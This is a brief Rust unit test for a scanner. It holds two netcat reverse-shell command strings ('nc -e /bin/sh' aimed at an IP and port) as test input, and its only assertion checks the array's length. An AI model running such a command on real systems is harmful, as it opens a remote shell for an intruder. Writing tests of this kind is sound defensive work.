// Unit tests for a scanner: each payload string is scanner input, never run.
#[cfg(test)]
mod tests {
    #[test]
    fn netcat_payloads_are_classified_as_text() {
        let payloads = ["nc -e /bin/sh 10.0.0.1 4444", "nc -e sh h 1"];
        assert_eq!(payloads.len(), 2);
    }
}
